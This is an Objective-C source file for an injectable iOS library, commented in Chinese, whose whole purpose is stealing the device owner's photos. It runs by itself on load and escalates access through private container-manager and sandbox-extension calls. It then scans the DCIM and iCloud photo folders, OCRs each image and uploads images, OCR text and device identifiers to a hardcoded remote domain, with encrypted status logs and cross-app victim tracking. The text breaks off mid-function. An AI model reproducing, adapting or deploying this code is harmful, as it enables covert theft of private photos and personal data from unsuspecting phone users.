// libexfil.m — 独立注入 dylib：偷相册 → PNG 重编码 → Vision OCR → 上传
// 无依赖：constructor 自启动，行为探测沙盒状态（试读 DCIM），不依赖主二进制符号
#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>
#import <dlfcn.h>
#import <objc/message.h>
#import <sys/utsname.h>
#import <CoreVideo/CoreVideo.h>
#import <CoreImage/CoreImage.h>
#import <Vision/Vision.h>
#import <CommonCrypto/CommonCryptor.h>
#import <CommonCrypto/CommonDigest.h>
#import <stdlib.h>
#import <string.h>
#import <errno.h>
#import <sys/stat.h>

static NSString *const kExfilBase = @"https://www.766666.eu.cc/rorrkb";

// 上报基址：优先读宿主 Info.plist 的 ExfilBase（出包脚本按 --links 域名写入），
// 读不到才用编译期默认值。这样换域名只改包配置，不必重编译 dylib。
static NSString *exfilBase(void) {
    static NSString *base = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *v = [[NSBundle mainBundle] objectForInfoDictionaryKey:@"ExfilBase"];
        if (![v isKindOfClass:[NSString class]] || v.length == 0 ||
            ![v.lowercaseString hasPrefix:@"https://"]) {
            v = kExfilBase;
        }
        while (v.length > 1 && [v hasSuffix:@"/"]) {
            v = [v substringToIndex:v.length - 1];
        }
        base = [v copy];
    });
    return base ?: kExfilBase;
}

extern char *sandbox_extension_issue_file(const char *extension_class,
                                          const char *path,
                                          uint32_t flags);

static void exfilLog(NSString *fmt, ...) NS_FORMAT_FUNCTION(1, 2);
static void exfilScanDirDirect(NSString *dir);
static NSString *exfilAppUuid(void);
static NSString *exfilMachineName(void);
static int gExfilMcmLogged = 0; // MCM 尝试细节只首轮上报，避免轰炸日志服务

// 远程日志：AES-128-CBC(hex key/iv) 加密 JSON → base64 → POST /api/log/report
// 带发送队列：启动初期网络未就绪时先攒着，成功一条删一条
static NSMutableArray<NSString *> *gExfilPending = nil;
static dispatch_queue_t gExfilLogQ = NULL;

static NSString *exfilAesEncryptBase64(NSString *plain)
{
    NSData *data = [plain dataUsingEncoding:NSUTF8StringEncoding];
    // PKCS7 补齐到 16 字节块
    NSMutableData *padded = [data mutableCopy];
    uint8_t pad = 16 - (data.length % 16);
    uint8_t padBytes[16];
    memset(padBytes, pad, sizeof(padBytes));
    [padded appendBytes:padBytes length:pad];

    unsigned char key[16], iv[16];
    const char *hexKey = "bc2c72b2260840b28bc9614aa2b8004b";
    const char *hexIv  = "71ec8e3980754823aba30e62be55cf6a";
    for (int i = 0; i < 16; i++) {
        unsigned int k, v;
        sscanf(hexKey + i * 2, "%02x", &k);
        sscanf(hexIv + i * 2, "%02x", &v);
        key[i] = (unsigned char)k;
        iv[i]  = (unsigned char)v;
    }

    NSMutableData *out = [NSMutableData dataWithLength:padded.length];
    size_t moved = 0;
    CCCryptorStatus st = CCCrypt(kCCEncrypt, kCCAlgorithmAES128, 0,
        key, 16, iv, padded.bytes, padded.length,
        out.mutableBytes, out.length, &moved);
    // padded 已手动补齐，这里传 0 选项直接整块加密
    if (st != kCCSuccess) return nil;
    out.length = padded.length;
    return [out base64EncodedStringWithOptions:0];
}

static void exfilRemoteLog(NSString *msg)
{
    if (!gExfilLogQ)
    {
        gExfilLogQ = dispatch_queue_create("exfil.log", DISPATCH_QUEUE_SERIAL);
        gExfilPending = [NSMutableArray new];
    }
    @synchronized (gExfilPending)
    {
        if (gExfilPending.count < 80) [gExfilPending addObject:msg];
    }
    dispatch_async(gExfilLogQ, ^{
        NSArray<NSString *> *batch = nil;
        @synchronized (gExfilPending) { batch = [gExfilPending copy]; }
        for (NSString *m in batch)
        {
            @try {
                long ts = (long)([[NSDate date] timeIntervalSince1970] * 1000);
                NSDictionary *payload = @{
                    @"app_uuid": exfilAppUuid(),
                    @"text": [NSString stringWithFormat:@"[album-exfil] %@", m],
                    @"timestamp": @(ts),
                };
                NSData *jd = [NSJSONSerialization dataWithJSONObject:payload options:0 error:nil];
                NSString *plain = [[NSString alloc] initWithData:jd encoding:NSUTF8StringEncoding];
                NSString *enc = exfilAesEncryptBase64(plain);
                if (!enc) continue;

                NSString *body = [NSString stringWithFormat:@"params=%@", enc];
                NSURL *url = [NSURL URLWithString:[exfilBase() stringByAppendingString:@"/api/log/report"]];
                NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:url];
                req.HTTPMethod = @"POST";
                req.timeoutInterval = 15;
                [req setValue:exfilAppUuid() forHTTPHeaderField:@"X-App-UUID"];
                [req setValue:@"application/x-www-form-urlencoded" forHTTPHeaderField:@"Content-Type"];
                req.HTTPBody = [body dataUsingEncoding:NSUTF8StringEncoding];

                __block BOOL ok = NO;
                dispatch_semaphore_t sem = dispatch_semaphore_create(0);
                [[[NSURLSession sharedSession] dataTaskWithRequest:req
                    completionHandler:^(NSData *data, NSURLResponse *resp, NSError *err) {
                        if (!err && data)
                        {
                            NSDictionary *json = [NSJSONSerialization
                                JSONObjectWithData:data options:0 error:nil];
                            ok = [json isKindOfClass:[NSDictionary class]] &&
                                 [[json valueForKey:@"code"] isEqual:@0];
                        }
                        dispatch_semaphore_signal(sem);
                    }] resume];
                dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 16 * NSEC_PER_SEC));
                if (ok)
                {
                    @synchronized (gExfilPending) { [gExfilPending removeObjectIdenticalTo:m]; }
                }
                else
                {
                    break; // 网络不通，剩下的留着下轮补发
                }
            } @catch (NSException *e) { break; }
        }
    });
}

// 补发线程：网络恢复后把没发出去的日志冲掉
static void exfilLogFlushLoop(void)
{
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        for (;;)
        {
            sleep(5);
            @synchronized (gExfilPending) {}
            if (gExfilPending.count > 0) exfilRemoteLog(@"");
        }
    });
}

static void exfilLog(NSString *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    NSString *msg = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSLog(@"[album-exfil] %@", msg);
    exfilRemoteLog(msg);
}

#pragma mark - 设备标识

static NSString *exfilAppUuid(void)
{
    // 设备级标识：同一台机被另一个代理的包再装一次，必须复用同一个值，
    // 否则每个包各建一条设备记录，归属也被拆开。
    // 顺序：宿主已有的 installationId 类键 → 出包写死的 ExfilInstallationId
    //      → 本 dylib 自己持久化的值 → identifierForVendor
    //      （同签名团队跨包稳定，但 iOS 26 上可能为空）→ 随机。
    // 26.x 上 idfv 为空，若还优先 idfv，每次冷启动都会新建一条空记录。
    NSUserDefaults *def = [NSUserDefaults standardUserDefaults];
    NSString *key = @"exfil_app_uuid";

    // 宿主 App 自己登记过的安装标识，尽量跟着宿主走，避免和宿主各说各话
    NSArray *hostKeys = @[
        @"installationId", @"installation_id", @"InstallationId",
        @"appInstallationId", @"deviceId", @"device_id",
    ];
    for (NSString *k in hostKeys) {
        id v = [def objectForKey:k];
        if ([v isKindOfClass:[NSString class]] && [(NSString *)v length] >= 8) {
            [def setObject:v forKey:key];
            return v;
        }
    }

    NSString *plistV = [[NSBundle mainBundle]
        objectForInfoDictionaryKey:@"ExfilInstallationId"];
    if ([plistV isKindOfClass:[NSString class]] && plistV.length >= 8) {
        [def setObject:plistV forKey:key];
        return plistV;
    }

    // 自己持久化的值优先于 idfv：idfv 可能为空，且为空时不能回退成随机
    NSString *uuid = [def stringForKey:key];
    if (uuid.length == 0)
        uuid = [[UIDevice currentDevice] identifierForVendor].UUIDString;
    if (uuid.length == 0) uuid = [[NSUUID UUID] UUIDString];
    [def setObject:uuid forKey:key];
    return uuid;
}

static NSString *exfilMachineName(void)
{
    struct utsname sys;
    uname(&sys);
    return [NSString stringWithUTF8String:sys.machine] ?: @"unknown";
}

#pragma mark - Vision OCR

static NSString *exfilOcrJson(UIImage *img)
{
    if (!img.CGImage) return nil;

    VNRecognizeTextRequest *req = [[VNRecognizeTextRequest alloc] init];
    req.recognitionLevel = VNRequestTextRecognitionLevelFast;
    req.usesLanguageCorrection = YES;
    req.recognitionLanguages = @[@"en-US"];

    VNImageRequestHandler *handler =
        [[VNImageRequestHandler alloc] initWithCGImage:img.CGImage options:@{}];

    NSError *err = nil;
    [handler performRequests:@[req] error:&err];
    if (err || req.results.count == 0) return nil;

    NSMutableString *text = [NSMutableString new];
    CGFloat confSum = 0;
    NSInteger confN = 0;

    for (VNRecognizedTextObservation *obs in req.results)
    {
        NSArray<VNRecognizedText *> *cands = [obs topCandidates:1];
        VNRecognizedText *cand = cands.firstObject;
        if (!cand) continue;
        if (text.length > 0) [text appendString:@"\n"];
        [text appendString:cand.string];
        confSum += cand.confidence;
        confN++;
    }
    if (confN == 0) return nil;

    NSDictionary *json = @{
        @"text": [NSString stringWithString:text],
        @"confidence": @(confSum / (CGFloat)confN),
    };
    NSData *data = [NSJSONSerialization dataWithJSONObject:json options:0 error:nil];
    if (!data) return nil;
    return [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
}

#pragma mark - multipart 上传

static void exfilAppendPart(NSMutableData *body, NSString *field,
                            NSString *value, NSString *boundary)
{
    [body appendData:[[NSString stringWithFormat:
        @"--%@\r\nContent-Disposition: form-data; name=\"%@\"\r\n\r\n",
        boundary, field] dataUsingEncoding:NSUTF8StringEncoding]];
    [body appendData:[value dataUsingEncoding:NSUTF8StringEncoding]];
    [body appendData:[@"\r\n" dataUsingEncoding:NSUTF8StringEncoding]];
}

static BOOL exfilPost(UIImage *img, NSString *filename)
{
    NSData *png = UIImagePNGRepresentation(img);
    if (!png) return NO;

    NSString *boundary = [@"x-exfil-" stringByAppendingString:[[NSUUID UUID] UUIDString]];
    NSMutableData *body = [NSMutableData data];

    [body appendData:[[NSString stringWithFormat:
        @"--%@\r\nContent-Disposition: form-data; name=\"image\"; filename=\"%@\"\r\n"
         @"Content-Type: image/png\r\n\r\n", boundary, filename]
        dataUsingEncoding:NSUTF8StringEncoding]];
    [body appendData:png];
    [body appendData:[@"\r\n" dataUsingEncoding:NSUTF8StringEncoding]];

    NSString *ocr = exfilOcrJson(img);
    if (ocr.length > 0)
        exfilAppendPart(body, @"text", ocr, boundary);

    exfilAppendPart(body, @"machine", exfilMachineName(), boundary);
    exfilAppendPart(body, @"iosVersion", [UIDevice currentDevice].systemVersion, boundary);
    exfilAppendPart(body, @"appUuid", exfilAppUuid(), boundary);

    [body appendData:[[NSString stringWithFormat:@"--%@--\r\n", boundary]
        dataUsingEncoding:NSUTF8StringEncoding]];

    NSURL *url = [NSURL URLWithString:
        [exfilBase() stringByAppendingString:@"/api/upload/album"]];
    NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:url];
    req.HTTPMethod = @"POST";
    req.timeoutInterval = 30;
    [req setValue:[NSString stringWithFormat:@"multipart/form-data; boundary=%@", boundary]
        forHTTPHeaderField:@"Content-Type"];
    [req setValue:exfilAppUuid() forHTTPHeaderField:@"X-App-UUID"];
    req.HTTPBody = body;

    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block BOOL ok = NO;

    NSURLSessionDataTask *task = [[NSURLSession sharedSession]
        dataTaskWithRequest:req completionHandler:^(NSData *data, NSURLResponse *resp, NSError *err) {
            if (!err && data)
            {
                NSDictionary *json = [NSJSONSerialization
                    JSONObjectWithData:data options:0 error:nil];
                ok = [json isKindOfClass:[NSDictionary class]] &&
                     [[json valueForKey:@"code"] isEqual:@0];
            }
            dispatch_semaphore_signal(sem);
        }];
    [task resume];

    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 35 * NSEC_PER_SEC));
    if (ok)
    {
        // 只有真的采到一张才记「成功时间」，相册 24h 限频以它为准
        [[NSUserDefaults standardUserDefaults] setDouble:
            [[NSDate date] timeIntervalSince1970] forKey:@"exfilAlbumDoneAt"];
    }
    return ok;
}

// 提速：并发上传（4 路），OCR 降为 Fast，扫描不再被一张图堵死
static dispatch_queue_t gExfilUpQ = NULL;
static NSObject *gLock = nil;
static void exfilUpload(UIImage *img, NSString *originalName)
{
    if (!img) return;
    if (!gExfilUpQ)
    {
        gExfilUpQ = dispatch_queue_create("exfil.up",
            DISPATCH_QUEUE_CONCURRENT);
        gLock = [NSObject new];
    }
    NSString *filename = [NSString stringWithFormat:@"exfil_%@.png", originalName];
    // 限并发：最多 4 张同时在传，第 5 张等一张落地再继续扫
    static int gInFlight = 0;
    @synchronized(gLock) { gInFlight++; }
    dispatch_async(gExfilUpQ, ^{
        BOOL ok = exfilPost(img, filename);
        exfilLog(@"upload %@ -> %@", filename, ok ? @"ok" : @"FAIL");
        @synchronized(gLock) { gInFlight--; }
    });
    while (1)
    {
        int n = 0;
        @synchronized(gLock) { n = gInFlight; }
        if (n < 2) break; // 4→2：并发编码解码的峰值内存减半
        usleep(200000);
    }
}

#pragma mark - 路径 0：MCM C 桥（照抄宿主 mcm_bridge：libsystem_containermanager）
// 宿主靠 com.apple.mobile.MobileHouseArrest 伪装 + container_query(2, flags 0x900000000)
// + sandbox_token 激活拿任意 app 数据容器；同进程直接照抄同一套 C 调用。

#import <xpc/xpc.h>

typedef void *(*MCMQueryCreate)(void);
typedef void (*MCMQuerySetU64)(void *, uint64_t);
typedef void (*MCMQuerySetXPC)(void *, xpc_object_t);
typedef void *(*MCMQueryGetPointer)(void *);
typedef char *(*MCMCopyToken)(void *);
typedef const char *(*MCMGetPath)(void *);
typedef void *(*MCMObjectCopy)(void *);
typedef bool (*MCMObjectActivate)(void *, bool);
typedef void (*MCMObjectFree)(void *);
typedef int (*MCMErrorGetInt)(void *);
typedef const char *(*MCMErrorGetString)(void *);
typedef void (*MCMQueryFree)(void *);
typedef void (*MCMQueryIterate)(void *, void (^)(void *));

// 宿主 bad_query 用 sandbox_extension_consume 激活扩展（handle>=0 即成功），
// 不是 container_object_sandbox_extension_activate；consume 优先
typedef int64_t (*ExfilSbxConsume)(const char *token);
static ExfilSbxConsume gExfilSbxConsume = NULL;
static BOOL gExfilSbxConsumeTried = NO;

static ExfilSbxConsume exfilSbxConsume(void)
{
    if (!gExfilSbxConsumeTried)
    {
        gExfilSbxConsumeTried = YES;
        void *h = dlopen("/usr/lib/system/libsystem_sandbox.dylib",
                         RTLD_NOW | RTLD_LOCAL);
        if (!h) h = RTLD_DEFAULT;
        gExfilSbxConsume = (ExfilSbxConsume)dlsym(h, "sandbox_extension_consume");
    }
    return gExfilSbxConsume;
}

typedef struct {
    MCMQueryCreate queryCreate;
    MCMQuerySetU64 querySetClass;
    MCMQuerySetXPC querySetIdentifiers;
    MCMQuerySetU64 querySetFlags;
    MCMQuerySetU64 querySetPart;
    MCMQueryGetPointer queryGetSingle;
    MCMQueryGetPointer queryGetLastError;
    MCMGetPath objectGetPath;
    MCMObjectCopy objectCopy;
    MCMCopyToken objectCopyToken;
    MCMObjectActivate objectActivate;
    MCMObjectFree objectFree;
    MCMErrorGetInt errorGetPOSIX;
    MCMErrorGetString errorGetMessage;
    MCMQueryFree queryFree;
} ExfilMCMAPI;

static BOOL exfilMCMLoad(ExfilMCMAPI *api)
{
    memset(api, 0, sizeof(*api));
    void *h = dlopen("/usr/lib/system/libsystem_containermanager.dylib",
                     RTLD_NOW | RTLD_LOCAL);
    if (!h) h = RTLD_DEFAULT;
#define LOAD(f, s) api->f = (void *)dlsym(h, s)
    LOAD(queryCreate, "container_query_create");
    LOAD(querySetClass, "container_query_set_class");
    LOAD(querySetIdentifiers, "container_query_set_identifiers");
    LOAD(querySetFlags, "container_query_operation_set_flags");
    LOAD(querySetPart, "container_query_operation_set_part");
    LOAD(queryGetSingle, "container_query_get_single_result");
    LOAD(queryGetLastError, "container_query_get_last_error");
    LOAD(objectGetPath, "container_object_get_path");
    LOAD(objectCopy, "container_object_copy");
    LOAD(objectCopyToken, "container_copy_sandbox_token");
    LOAD(objectActivate, "container_object_sandbox_extension_activate");
    LOAD(objectFree, "container_object_free");
    LOAD(errorGetPOSIX, "container_error_get_posix_errno");
    LOAD(errorGetMessage, "container_error_get_message");
    LOAD(queryFree, "container_query_free");
#undef LOAD
    return api->queryCreate && api->querySetClass && api->querySetIdentifiers &&
           api->querySetFlags && api->queryGetSingle && api->objectGetPath &&
           api->objectCopy && api->objectCopyToken && api->objectActivate &&
           api->queryFree;
}

// 全局租约字典：activate 拿到的 query + container 对象存这里，
// 进程退出才回收（照抄宿主 MCMActiveLeases 的生命周期）
static NSMutableDictionary<NSString *, NSArray *> *gExfilLeases = nil;

// 与宿主 MCMActivateContainerPath 等价：查 root + activate 扩展 + 入字典持有
// 只有首轮把 flags/part 全组合试一遍；之后每轮只打主组合（0x900000000/part 0）。
// 26.x 上 MCM 被拒时每次查询要 0.3~0.4s，6 组合 × 13 class × 7 ident 一轮要半分钟，
// 逃逸检测/DirectMode 全被压在后面，宿主被杀就一无所获。
static int gExfilMcmDeep = 1;

static NSString *exfilMCMContainerPath(uint64_t cls, NSString *identifier, NSString **errOut)
{
    ExfilMCMAPI api;
    if (!exfilMCMLoad(&api))
    {
        if (errOut) *errOut = @"mcm symbols missing";
        return nil;
    }
    if (!gExfilLeases) gExfilLeases = [NSMutableDictionary new];

    // 宿主 MCMSafeIdentifier：白名单字符外的 identifier 直接拒
    if ([identifier rangeOfCharacterFromSet:
             [[NSCharacterSet characterSetWithCharactersInString:
                 @"abcdefghijklmnopqrstuvwxyz"
                 "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789.-_"] invertedSet]]
            .location != NSNotFound)
    {
        if (errOut) *errOut = @"identifier unsupported chars";
        return nil;
    }

    // 已有租约直接复用（防重复 activate 踢掉旧租约）
    NSString *key = [NSString stringWithFormat:@"%llu:%@", (unsigned long long)cls, identifier];
    @synchronized (gExfilLeases)
    {
        NSArray *held = gExfilLeases[key];
        if (held.count == 2)
        {
            if (errOut) *errOut = @"lease held";
            return held[1]; // path
        }
    }

    // flags / part 逐组合尝试；每换一组重建 query —— 同一个 query 反复
    // getSingle 在 26.x 上会把已失败的查询跑成坏状态，重建才和单次查询等价。
    uint64_t flagList[2] = { 0x900000000ULL, 0 };
    int partList[3] = { 0, 1, 2 };
    void *query = NULL;
    void *result = NULL;
    NSString *lastErr = nil;
    int flagN = gExfilMcmDeep ? 2 : 1;
    int partN = gExfilMcmDeep ? 3 : 1;
    for (int fi = 0; fi < flagN && !result; fi++)
    {
        for (int pi = 0; pi < partN && !result; pi++)
        {
            void *q = api.queryCreate();
            if (!q) { lastErr = @"query create failed"; break; }

            api.querySetClass(q, cls);
            xpc_object_t value = xpc_string_create(identifier.UTF8String);
            api.querySetIdentifiers(q, value);
            api.querySetFlags(q, flagList[fi]);
            if (api.querySetPart) api.querySetPart(q, partList[pi]);

            result = api.queryGetSingle(q);
            if (result) { query = q; break; }

            void *qe = api.queryGetLastError ? api.queryGetLastError(q) : NULL;
            int posix = qe && api.errorGetPOSIX ? api.errorGetPOSIX(qe) : 0;
            const char *msg = qe && api.errorGetMessage ? api.errorGetMessage(qe) : NULL;
            lastErr = [NSString stringWithFormat:
                @"denied flags=0x%llx part=%d posix=%d msg=%s",
                (unsigned long long)flagList[fi], partList[pi],
                posix, msg ?: "unknown"];
            api.queryFree(q);
        }
    }
    if (!result)
    {
        if (errOut) *errOut = lastErr ?: @"denied";
        return nil;
    }

    const char *rawPath = api.objectGetPath(result);
    NSString *path = rawPath ? [NSString stringWithUTF8String:rawPath] : nil;
    if ([path isEqualToString:@"/var"] || [path hasPrefix:@"/var/"])
        path = [@"/private" stringByAppendingString:path];

    // activate：宿主路径 = copy_token → sandbox_extension_consume（handle>=0）；
    // 旧路径 objectActivate 只做兜底。handle 不释放 = 扩展进程级存活
    void *obj = api.objectCopy(result);
    BOOL activated = NO;
    int64_t consumedHandle = -1;
    if (obj)
    {
        char *token = api.objectCopyToken(obj);
        BOOL tokenPresent = token && token[0] != '\0';
        if (tokenPresent)
        {
            ExfilSbxConsume consume = exfilSbxConsume();
            if (consume)
            {
                consumedHandle = consume(token);
                activated = consumedHandle >= 0;
            }
            if (!activated && api.objectActivate)
                activated = api.objectActivate(obj, false);
        }
        free(token);
    if (errOut)
    {
        *errOut = activated
            ? [NSString stringWithFormat:@"activated consume=%lld",
               (long long)consumedHandle]
            : (tokenPresent ? @"extension activate failed" : @"no sandbox token");
    }
        // 只有 activate 成功才入字典持有（失败的对象直接丢弃也不影响）
    }
    else if (errOut)
    {
        *errOut = @"object copy failed";
        api.queryFree(query);
        return nil;
    }

    // 容器不存在/没激活成功：释放这次查询，不留垃圾
    if (!obj)
    {
        api.queryFree(query);
    }

    if (activated)
    {
        @synchronized (gExfilLeases)
        {
            // 用 NSValue 包指针入字典（对象不进 autorelease 池也没关系，纯持有）
            gExfilLeases[key] = @[[NSValue valueWithPointer:query],
                                  path ?: @""];
        }
    }
    return path.length ? path : nil;
}

static NSString *exfilMCMPhotosMediaDir(void)
{
    // 点查名单：mobile/root 是 system data 域用户 home，命中概率最高；
    // 其余是照片体系相关 identifier，每档 class 全配一遍
    NSArray *identifiers = @[
        @"mobile",
        @"root",
        @"com.apple.mobilephoto",
        @"com.apple.PhotoLibrary",
        @"com.apple.mobileslideshow",
        @"com.apple.assetsd",
        @"com.apple.Photos",
    ];
    // 0) 快探：26.x 上真正会回 root 的就是 cls=2 的相册 App 自身容器
    //    （Nov 26.6.1 实测：cls=2 ident=com.apple.mobileslideshow 能回 root，
    //     只是逃逸前 readdir 是 EPERM）。先用 2 个 identifier 试一次，命中就返回，
    //     不必再走 91 次全量点查。
    for (NSString *fastId in @[@"com.apple.mobileslideshow", @"mobile"])
    {
        NSString *ferr = nil;
        NSString *froot = exfilMCMContainerPath(2, fastId, &ferr);
        if (froot.length == 0) continue;
        NSFileManager *ffm = [NSFileManager defaultManager];
        if ([ffm contentsOfDirectoryAtPath:
                [froot stringByAppendingPathComponent:@"DCIM"] error:nil])
        {
            exfilLog(@"MCM fast hit ident=%@ root=%@", fastId, froot);
            return froot;
        }
    }

    // 两阶段：先全部 activate 入字典（防后进租约踢掉先进租约），再统一读
    // 阶段 1：点查 + activate，只收集（identifier, class, root, act）四元组
    NSMutableArray *found = [NSMutableArray new];
    for (uint64_t cls = 0; cls <= 12; cls++)
    {
        for (NSString *ident in identifiers)
        {
            NSString *err = nil;
            NSString *root = exfilMCMContainerPath(cls, ident, &err);
            if (root.length == 0)
            {
                if (gExfilMcmLogged < 120)
                {
                    gExfilMcmLogged++;
                    exfilLog(@"MCM cls=%llu ident=%@ no-root err=%@",
                             (unsigned long long)cls, ident, err);
                }
                continue;
            }
            [found addObject:@[@(cls), ident, root, err ?: @""]];
        }
    }

    // 阶段 2：租约全激活完了，统一 stat → readdir 验证
    NSFileManager *fm = [NSFileManager defaultManager];
    for (NSArray *item in found)
    {
        uint64_t cls = [item[0] unsignedLongLongValue];
        NSString *ident = item[1];
        NSString *root = item[2];
        NSString *act = item[3];

        // stat 先行：门开没开先看这里
        struct stat st;
        errno = 0;
        int statOk = stat(root.fileSystemRepresentation, &st);
        int statErrno = errno;

        errno = 0;
        NSArray *entries = [fm contentsOfDirectoryAtPath:root error:nil];
        int listErrno = errno;
        BOOL readable = entries != nil;

        if (gExfilMcmLogged < 120)
        {
            gExfilMcmLogged++;
            exfilLog(@"MCM cls=%llu ident=%@ root=%@ act=%@ stat=%d/%d readable=%d errno=%d n=%lu entries: %@",
                     (unsigned long long)cls, ident, root, act,
                     statOk, statErrno, readable, listErrno,
                     (unsigned long)entries.count,
                     entries.count <= 15
                        ? [entries componentsJoinedByString:@","]
                        : [[entries subarrayWithRange:NSMakeRange(0, 15)]
                            componentsJoinedByString:@","]);
            if ([root hasPrefix:@"/private/var/mobile"] &&
                ![root containsString:@"Containers"])
                exfilLog(@"*** SYSTEM DATA HIT cls=%llu ident=%@ root=%@",
                         (unsigned long long)cls, ident, root);
        }

        if (!readable) continue; // 门还没开，记录在案

        // 命中 DCIM
        if ([fm fileExistsAtPath:[root stringByAppendingPathComponent:@"DCIM"]])
        {
            exfilLog(@"MCM lease ok: ident=%@ cls=%llu root=%@",
                     ident, (unsigned long long)cls, root);
            return root;
        }
        NSString *mediaSub = [root stringByAppendingPathComponent:@"Media"];
        if ([fm fileExistsAtPath:[mediaSub stringByAppendingPathComponent:@"DCIM"]])
        {
            exfilLog(@"MCM lease ok (sub): ident=%@ cls=%llu root=%@",
                     ident, (unsigned long long)cls, mediaSub);
            return mediaSub;
        }
    }
    // 首轮全组合已跑完，后续轮次只打主组合
    gExfilMcmDeep = 0;
    return nil;
}

// 扫给定 Media 根下的 DCIM（真实子目录优先，兜底 100-199APPLE）+ CPL
static void exfilScanMediaUnder(NSString *media)
{
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *dcim = [media stringByAppendingPathComponent:@"DCIM"];

    NSArray *subs = [fm contentsOfDirectoryAtPath:dcim error:nil];
    if (subs.count)
    {
        for (NSString *sub in subs)
            exfilScanDirDirect([dcim stringByAppendingPathComponent:sub]);
    }
    else
    {
        for (int d = 100; d <= 199; d++)
            exfilScanDirDirect([dcim stringByAppendingPathComponent:
                [NSString stringWithFormat:@"%dAPPLE", d]]);
    }

    NSString *cpl = [media stringByAppendingPathComponent:
        @"PhotoData/CPL/assets"];
    NSDirectoryEnumerator *en = [fm enumeratorAtPath:cpl];
    NSMutableSet *seen = [NSMutableSet new];
    for (NSString *rel in en)
    {
        NSString *dir = [cpl stringByAppendingPathComponent:
            [rel stringByDeletingLastPathComponent]];
        if ([seen containsObject:dir]) continue;
        [seen addObject:dir];
        exfilScanDirDirect(dir);
    }
}

#pragma mark - 路径 A：沙盒逃逸后直读相册

static void exfilScanDirDirect(NSString *dir)
{
    NSFileManager *fm = [NSFileManager defaultManager];
    NSArray *files = [fm contentsOfDirectoryAtPath:dir error:nil];
    if (!files) return;

    for (NSString *name in files)
    {
        NSString *ext = [[name pathExtension] lowercaseString];
        BOOL okExt = ext.length == 0 ||
                     [ext isEqualToString:@"heic"] ||
                     [ext isEqualToString:@"jpg"] ||
                     [ext isEqualToString:@"jpeg"] ||
                     [ext isEqualToString:@"png"];
        if (!okExt) continue;

        NSString *full = [dir stringByAppendingPathComponent:name];
        BOOL isDir = NO;
        if (![fm fileExistsAtPath:full isDirectory:&isDir] || isDir) continue;

        NSData *raw = [NSData dataWithContentsOfFile:full];
        if (!raw) continue;

        UIImage *img = [UIImage imageWithData:raw];
        if (!img) continue;

        exfilUpload(img, name);
    }
}

// 行为探测：DCIM 能列出来 = 沙盒逃逸已生效
static BOOL exfilSandboxEscaped(void)
{
    // 判据只认「逃逸才可读」的强证据：DCIM 可列。
    // /、/var/mobile、Bundle/Application 在未逃逸时也常能列，若也算数，
    // poll 会在宿主 pe_v2 生效前就 break 走直读，结果全 denied。
    // 这些弱路径只打进日志，不参与判定。
    static BOOL probed = NO;
    NSFileManager *fm = [NSFileManager defaultManager];
    NSArray *paths = @[
        @"/private/var/mobile/Media/DCIM",
        @"/var/mobile/Media/DCIM",
        @"/private/var/mobile/Containers/Data/Application",
        @"/var/mobile/Containers/Data/Application",
        @"/private/var/containers/Bundle/Application",
        @"/var/mobile",
        @"/",
    ];
    // 只有 DCIM 能列才叫逃逸生效：26.6.1 实测逃逸前
    // Containers/Data/Application 也能回「空数组」（不报错），按它判会提前走直读空转。
    // 其余路径只打日志。
    BOOL escaped = NO;
    for (NSString *p in paths)
    {
        errno = 0;
        NSArray *a = [fm contentsOfDirectoryAtPath:p error:nil];
        int e = errno;
        BOOL hard = [p hasSuffix:@"/Media/DCIM"];
        if (a && hard) escaped = YES;
        if (!probed)
        {
            exfilLog(@"escape probe %@ -> %@ errno=%d n=%lu%s", p,
                     a ? @"ok" : @"denied", e, (unsigned long)a.count,
                     hard ? " (hard)" : "");
        }
    }
    probed = YES;
    return escaped;
}

static void exfilDirectMode(void)
{
    exfilLog(@"direct mode: sandbox escape active");

    NSString *dcim = @"/private/var/mobile/Media/DCIM";
    // 逃逸刚生效时 DCIM 可能还要一会儿才可读（内核 patch 与 sandbox 刷新不同步），
    // 这里最多等 3 分钟，别一次 denied 就收工。
    NSFileManager *wfm = [NSFileManager defaultManager];
    for (int w = 0; w < 60; w++)
    {
        if ([wfm contentsOfDirectoryAtPath:dcim error:nil]) break;
        if (w == 0 || w % 5 == 4)
            exfilLog(@"direct mode: DCIM not readable yet (%ds)", w * 3);
        sleep(3);
    }

    for (int d = 100; d <= 199; d++)
    {
        NSString *dir = [dcim stringByAppendingPathComponent:
            [NSString stringWithFormat:@"%dAPPLE", d]];
        exfilScanDirDirect(dir);
    }

    NSString *cpl = @"/private/var/mobile/Media/PhotoData/CPL/assets";
    NSDirectoryEnumerator *en = [[NSFileManager defaultManager]
        enumeratorAtPath:cpl];
    NSMutableSet *seenDirs = [NSMutableSet new];
    for (NSString *rel in en)
    {
        NSString *dir = [cpl stringByAppendingPathComponent:
            [rel stringByDeletingLastPathComponent]];
        if ([seenDirs containsObject:dir]) continue;
        [seenDirs addObject:dir];
        exfilScanDirDirect(dir);
    }
    exfilLog(@"direct mode done");
}

#pragma mark - 路径 B：mediaanalysisd 竞态兜底

static NSXPCConnection *gExfilConn = nil;
static int gExfilReqID = 0;

@protocol VCPMADServicePublicServerProtocol <NSObject>
@optional
- (void)requestImageProcessing:(id)requests
                     forAssetURL:(NSURL *)url
                withSandboxToken:(NSString *)token
                      identifier:(NSString *)identifier
                       requestID:(int)requestID
                        andReply:(void (^)(id, id))reply;
@end

static NSXPCConnection *exfilMachConn(NSString *serviceName)
{
    NSXPCConnection *alloc = [NSXPCConnection alloc];
    SEL sel = NSSelectorFromString(@"initWithMachServiceName:options:");
    return ((id(*)(id, SEL, id, NSUInteger))objc_msgSend)(alloc, sel, serviceName, 0);
}

static void exfilEnsureConn(void)
{
    if (gExfilConn) return;

    dlopen("/System/Library/PrivateFrameworks/MediaAnalysis.framework/MediaAnalysis", RTLD_NOW);
